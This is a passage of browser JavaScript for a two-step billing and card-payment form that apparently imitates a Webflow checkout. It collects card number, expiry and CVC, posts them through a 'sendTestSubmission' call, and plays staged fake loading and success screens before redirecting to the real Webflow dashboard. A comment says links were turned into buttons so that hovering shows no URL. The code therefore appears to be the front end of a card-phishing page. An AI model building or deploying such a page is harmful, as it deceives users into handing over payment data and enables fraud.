    if (!cardInput.closest('.field')?.classList.contains('touched')) {
      renderCardIcon('brand', digits);
    } else {
      validateCard();
    }
    updateSaveButton();
  });

  cardInput.addEventListener('blur', () => {
    const field = cardInput.closest('.field');
    field?.classList.add('touched');

    if (!digitsOnly(cardInput.value) && !paymentSubmitted()) {
      field?.classList.remove('error');
      renderCardIcon('brand', '');
      updateSaveButton();
      return;
    }

    validateCard();
    updateSaveButton();
  });

  // Expiry input UX — always renders a four-digit year.
  expiryInput.addEventListener('input', () => {
    expiryInput.value = formatExpiry(expiryInput.value);
    if (expiryInput.closest('.field')?.classList.contains('touched')) validateExpiry();
    updateSaveButton();
  });

  expiryInput.addEventListener('keydown', e => {
    if (['Backspace', 'Delete'].includes(e.key)) {
      const start = expiryInput.selectionStart ?? 0;
      const end = expiryInput.selectionEnd ?? 0;
      const value = expiryInput.value;

      // When the caret sits at the end of "MM/", a single backspace
      // should drop the slash, not immediately recreate it.
      if (
        e.key === 'Backspace' &&
        start === value.length &&
        end === value.length &&
        value.endsWith('/')
      ) {
        e.preventDefault();
        expiryInput.value = value.slice(0, -1);
        if (expiryInput.closest('.field')?.classList.contains('touched')) validateExpiry();
        updateSaveButton();
        return;
      }

      return;
    }

    if (['Tab', 'ArrowLeft', 'ArrowRight', 'Home', 'End'].includes(e.key)) return;

    if (!/^\d$/.test(e.key) && e.key !== '/') {
      e.preventDefault();
    }
  });

  // Autofill and paste can drop a two-digit year in — expand it on the way out.
  expiryInput.addEventListener('blur', () => {
    const field = expiryInput.closest('.field');
    field?.classList.add('touched');

    if (expiryInput.value.trim()) {
      expiryInput.value = normalizeExpiry(expiryInput.value);
      validateExpiry();
    } else if (!paymentSubmitted()) {
      field?.classList.remove('error');
    } else {
      validateExpiry();
    }
    updateSaveButton();
  });

  expiryInput.addEventListener('change', () => {
    if (expiryInput.value.trim()) {
      expiryInput.value = normalizeExpiry(expiryInput.value);
      updateSaveButton();
    }
  });

  // CVC input UX.
  cvcInput.addEventListener('input', () => {
    cvcInput.value = digitsOnly(cvcInput.value).slice(0, 4);
    if (cvcInput.closest('.field')?.classList.contains('touched')) validateCvc();
    else renderCvcIcon('default');
    updateSaveButton();
  });

  cvcInput.addEventListener('blur', () => {
    const field = cvcInput.closest('.field');
    field?.classList.add('touched');

    if (!digitsOnly(cvcInput.value) && !paymentSubmitted()) {
      field?.classList.remove('error');
      renderCvcIcon('default');
      updateSaveButton();
      return;
    }

    validateCvc();
    updateSaveButton();
  });

  // Step 1 -> Step 2.
  billingForm.addEventListener('submit', e => {
    e.preventDefault();
    if (busy) return;

    billingForm.dataset.submitted = 'true';
    if (!validateBilling()) return;
    transitionToStep(2, 2600);
  });

  // Back -> Step 1.
  backButton.addEventListener('click', () => {
    if (busy) return;
    showStep(1);
    window.scrollTo({top: 0, behavior: 'smooth'});
  });

  // Final submission.
  paymentForm.addEventListener('submit', async e => {
    e.preventDefault();
    if (busy) return;

    paymentForm.dataset.submitted = 'true';

    // Force the full year into the field before anything reads it.
    if (expiryInput.value.trim()) {
      expiryInput.value = normalizeExpiry(expiryInput.value);
    }

    const billingOK = validateBilling();
    const cardOK = validateCard();
    const expiryOK = validateExpiry();
    const cvcOK = validateCvc();

    if (!billingOK || !cardOK || !expiryOK || !cvcOK) {
      if (!billingOK) showStep(1);
      return;
    }

    busy = true;
    showLoader();
    progress.style.width = '100%';

    const result = await sendTestSubmission();

    if (result === "failed") {
      busy = false;
      showStep(2);
      sendStatus.classList.remove('hidden');
      sendStatus.textContent = tt("sendFailed");
      return;
    }

    sendStatus.classList.remove('hidden');
    sendStatus.textContent = tt("sent");

    window.setTimeout(() => {
      spinner.style.display = 'none';
      success.style.display = 'flex';
      success.classList.add('show');
      loader.setAttribute('aria-busy', 'false');

      window.setTimeout(() => {
        window.location.href = 'https://webflow.com/dashboard';
      }, 950);
    }, 2400);
  });

  // Brand and Cancel are buttons now, so hovering shows no URL in the status bar.
  document.getElementById('brandLink').addEventListener('click', () => {
    window.location.href = 'https://webflow.com/dashboard';
  });

  document.getElementById('cancelLink').addEventListener('click', () => {
    window.location.href = 'https://webflow.com/dashboard';
  });

  renderCardIcon('brand', '');
  renderCvcIcon('default');

  // Initial page load: spinner, then skeleton, then Billing. Header is untouched.
  function bootSequence() {
    showLoader();

    window.setTimeout(() => {
      spinner.style.display = 'none';
      skeleton.classList.remove('hidden');

      window.setTimeout(() => {
        skeleton.classList.add('hidden');
        showStep(1);
      }, 1700);
    }, 1600);
  }

  bootSequence();
});
